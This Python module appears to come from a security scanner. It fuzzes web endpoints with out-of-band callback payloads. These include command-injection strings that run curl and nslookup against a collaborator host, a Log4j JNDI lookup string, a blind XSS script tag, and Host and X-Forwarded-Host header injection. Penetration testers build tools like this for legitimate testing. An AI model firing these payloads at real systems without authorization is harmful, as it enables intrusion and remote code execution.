"""
core/oast_fuzzer.py
Target-Agnostic Out-Of-Band (OAST / Burp Collaborator) Active Parameter Fuzzer.

Injects unique cloud callback tokens into candidate endpoints across:
1. URL/Path parameters (Blind SSRF)
2. String/Command parameters (Blind RCE, Log4j, Blind XSS)
3. Reverse Proxy & Routing Headers (Host Header Injection, X-Forwarded-Host)
"""

import concurrent.futures
import json
import logging
import re
import urllib.parse
import urllib.request
from typing import Any, Dict, List, Optional, Set, Tuple

from core.capability_mapper import CapabilityMapper

logger = logging.getLogger("ai_asset_discovery.core.oast_fuzzer")


class OASTFuzzer:
    """
    Active Out-of-band fuzzer dispatching Collaborator and Interactsh tokens.
    """

    def __init__(self, oast_engine: Any, auth_headers: Optional[Dict[str, str]] = None, timeout: float = 4.0):
        self.oast_engine = oast_engine
        self.auth_headers = auth_headers or {}
        self.timeout = timeout
        self._consecutive_timeouts = 0
        self._circuit_tripped = False

    def _send_probe(self, url: str, method: str = "GET", headers: Optional[Dict[str, str]] = None, body: Optional[bytes] = None):
        """Sends a single probe safely with timeout and circuit-breaker."""
        if self._circuit_tripped:
            return

        req_headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AIAssetDiscovery/1.0",
        }
        if self.auth_headers:
            req_headers.update(self.auth_headers)
        if headers:
            req_headers.update(headers)

        try:
            req = urllib.request.Request(url, data=body, headers=req_headers, method=method)
            with urllib.request.urlopen(req, timeout=self.timeout) as resp:
                resp.read(512)
            self._consecutive_timeouts = 0
        except (urllib.error.URLError, TimeoutError, OSError) as e:
            self._consecutive_timeouts += 1
            if self._consecutive_timeouts >= 3:
                self._circuit_tripped = True
                logger.warning(
                    f"[OAST Fuzzer] Circuit breaker tripped (3 consecutive connection failures/timeouts: {e}). "
                    f"Aborting remaining parameter probes for target."
                )
        except Exception:
            # Blind injection probes frequently produce application-layer errors
            pass

    def fuzz_parameterized_url(self, target_url: str):
        """Fuzzes query parameters and REST path parameters with target-agnostic OAST payloads."""
        if not target_url or self._circuit_tripped:
            return

        parsed = urllib.parse.urlparse(target_url)
        params = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
        if not params:
            # Check for REST path parameters like /user/1, /items/42, /orders/uuid
            path_segments = [s for s in parsed.path.split("/") if s]
            for idx, seg in enumerate(path_segments):
                if re.match(r"^(\d+|[0-9a-fA-F-]{8,})$", seg):
                    nonce, collab_url = self.oast_engine.generate_token(target_url, f"path_seg_{idx}", "ssrf")
                    mutated_segments = list(path_segments)
                    mutated_segments[idx] = collab_url
                    probe_url = urllib.parse.urlunparse(parsed._replace(path="/" + "/".join(mutated_segments)))
                    self._send_probe(probe_url)
            return

        for param_name, vals in params.items():
            sample_val = vals[0] if vals else ""
            p_type = CapabilityMapper.classify_parameter_type(param_name, sample_val)
            p_name_low = param_name.lower()

            # 1. Blind SSRF injection for URL/Path parameters
            if p_type == "URL_PATH" or any(k in p_name_low for k in ("url", "link", "file", "dest", "src", "img", "redirect", "uri", "return", "next", "host")):
                nonce, collab_url = self.oast_engine.generate_token(target_url, param_name, "ssrf")
                # Mutate parameter with collaborator URL
                mutated_params = dict(params)
                mutated_params[param_name] = [collab_url]
                probe_url = urllib.parse.urlunparse(parsed._replace(query=urllib.parse.urlencode(mutated_params, doseq=True)))
                self._send_probe(probe_url)

            # 2. Blind RCE, Log4j, and Blind XSS for string/free-text parameters
            if p_type in ("STRING_TEXT", "INTEGER") or any(k in p_name_low for k in ("input", "cmd", "q", "search", "name", "feedback", "email", "data")):
                nonce, collab_url = self.oast_engine.generate_token(target_url, param_name, "cmdi")
                collab_host = urllib.parse.urlparse(collab_url).netloc or collab_url.replace("http://", "").split("/")[0]

                payloads = [
                    f"; curl -s {collab_url} #",
                    f"| curl -s {collab_url} #",
                    f"| nslookup {collab_host} #",
                    f"${{jndi:ldap://{collab_host}/a}}",
                    f"\"><script src=\"{collab_url}\"></script>",
                ]

                for p_payload in payloads:
                    mutated_params = dict(params)
                    mutated_params[param_name] = [p_payload]
                    probe_url = urllib.parse.urlunparse(parsed._replace(query=urllib.parse.urlencode(mutated_params, doseq=True)))
                    self._send_probe(probe_url)

    def fuzz_headers(self, target_url: str):
        """Dispatches Host and X-Forwarded-Host injection probes."""
        if not target_url or self._circuit_tripped:
            return
        nonce, collab_url = self.oast_engine.generate_token(target_url, "header", "ssrf")
        collab_host = urllib.parse.urlparse(collab_url).netloc or collab_url.replace("http://", "").split("/")[0]

        # Probe 1: X-Forwarded-Host / X-Forwarded-For
        header_payloads = {
            "X-Forwarded-Host": collab_host,
            "X-Forwarded-For": collab_host,
            "X-Client-IP": collab_host,
            "X-Real-IP": collab_host,
        }
        self._send_probe(target_url, headers=header_payloads)

        # Probe 2: Mutated Host Header
        try:
            parsed = urllib.parse.urlparse(target_url)
            port_part = f":{parsed.port}" if parsed.port else ""
            custom_host_header = {"Host": f"{collab_host}{port_part}"}
            self._send_probe(target_url, headers=custom_host_header)
        except Exception:
            pass

    def run_fuzzer(self, candidate_urls: List[str], concurrency: int = 8):
        """
        Executes parallel out-of-band fuzzing over all candidate parameterized URLs and headers.
        """
        if not self.oast_engine:
            return

        self._consecutive_timeouts = 0
        self._circuit_tripped = False

        urls_to_fuzz = list(dict.fromkeys(candidate_urls))
        header_targets = [
            u for u in urls_to_fuzz
            if any(k in u.lower() for k in ("/collab", "/host", "/reset", "/forgot", "/headers"))
        ]
        # Also fuzz base root
        if urls_to_fuzz and urls_to_fuzz[0] not in header_targets:
            header_targets.append(urls_to_fuzz[0])

        logger.info(f"[OAST Fuzzer] Starting out-of-band injection across {len(urls_to_fuzz)} parameter endpoints and {len(header_targets)} header targets...")

        with concurrent.futures.ThreadPoolExecutor(max_workers=concurrency) as executor:
            # Parameter & path probes
            futures = [executor.submit(self.fuzz_parameterized_url, u) for u in urls_to_fuzz]
            # Header injection probes
            futures.extend([executor.submit(self.fuzz_headers, hu) for hu in header_targets])
            concurrent.futures.wait(futures, timeout=60)

        logger.info("[OAST Fuzzer] Injection phase complete. All callbacks registered in OAST engine.")
